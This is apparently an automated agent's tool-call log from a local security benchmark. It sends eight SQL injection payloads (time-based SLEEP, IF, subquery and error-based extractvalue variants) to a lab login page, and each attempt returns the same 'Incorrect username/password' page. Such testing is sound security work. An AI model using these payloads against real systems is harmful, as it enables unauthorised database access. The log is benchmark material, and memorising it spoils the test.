# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5ndiTtOwWSIWxhUPRl7BImHqd
- **Identifier**: sqli_time_login

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form:
    password: '{{params::row(p)}}'
    username: '{{params::row(u)}}'
fuzztag: true
https: auto
max-body-size: 120
max-requests: 8
method: POST
query: {}
redirect-times: 0
runtime_id: 600acb6a-587c-4b21-8447-1e65c1c23c08
timeout: 20
url: http://127.0.0.1:33085/login.php
variables:
    p:
        - x
        - x
        - x
        - x
        - SLEEP(5)
        - x
        - x
        - x
    u:
        - admin
        - admin' AND SLEEP(5)-- -
        - ''' OR SLEEP(5)-- -'
        - ''' OR IF(1=1,SLEEP(5),0)-- -'
        - ''' OR SLEEP(5)-- -'
        - admin' AND extractvalue(1,concat(0x7e,version()))-- -
        - admin' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -
        - admin" AND SLEEP(5)-- -
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 25\r\n\r\npassword=x\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 274,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-2516848356.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 49\r\n\r\npassword=x\u0026username=admin%27+AND+SLEEP%285%29--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 298,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1972583629.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\npassword=x\u0026username=%27+OR+SLEEP%285%29--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 292,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-2698123737.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 63\r\n\r\npassword=x\u0026username=%27+OR+IF%281%3D1%2CSLEEP%285%29%2C0%29--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 312,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1799501488.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 3,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 54\r\n\r\npassword=SLEEP%285%29\u0026username=%27+OR+SLEEP%285%29--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 303,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-3827250125.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 3,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 91\r\n\r\npassword=x\u0026username=admin%27+AND+extractvalue%281%2Cconcat%280x7e%2Cversion%28%29%29%29--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 340,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1611975527.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 4,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 83\r\n\r\npassword=x\u0026username=admin%27+AND+%28SELECT+1+FROM+%28SELECT+SLEEP%285%29%29a%29--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 332,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-2257913122.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    },
    {
      "artifact_error": null,
      "body_size": 1135,
      "duration_ms": 4,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 49\r\n\r\npassword=x\u0026username=admin%22+AND+SLEEP%285%29--+-",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 298,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1123\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"style.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"sidebar\"\u003e\n        \u003cdiv class=\"logo\"\u003e\n            \u003cimg src=\"images/logo.png\" width=\"120\" height=\"100\"\u003e\n        \u003c/div\u003e\n        \u003cul\u003e\n            \u003cli\u003e\u003ca href=\"/home.php\"\u003eHome\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/about.php\"\u003eAbout\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/contact.php\"\u003eContact\u003c/a\u003e\u003c/li\u003e\n            \u003cli\u003e\u003ca href=\"/login.php\"\u003eLogin\u003c/a\u003e\u003c/li\u003e\n        \u003c/ul\u003e\n    \u003c/div\u003e\n    \u003cdiv class=\"content\"\u003e\n        \u003ch1\u003eLogin\u003c/h1\u003e\n                \u003cform action=\"login.php\" method=\"post\"\u003e\n            \u003clabel for=\"username\"\u003eUsername:\u003c/label\u003e\n            \u003cinput type=\"text\" id=\"username\" name=\"username\" required\u003e\n            \n            \u003clabel for=\"password\"\u003ePassword:\u003c/label\u003e\n            \u003cinput type=\"password\" id=\"password\" name=\"password\" required\u003e\n            \n            \u003cinput type=\"submit\" value=\"Login\"\u003e\n        \u003c/form\u003e\n        \u003cp\u003eIncorrect username/password\u003c/p\u003e    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1830215898.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:31:24 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConn",
      "response_received": true,
      "response_size": 1313,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33085/login.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-results-3927186427.txt",
  "request_completed_count": 8,
  "request_count": 8,
  "request_sent_count": 8,
  "response_received_count": 8,
  "status_code_distribution": {
    "200": 8
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 8 requests, concurrent=1 ===
[info] [1/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=3ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=3ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
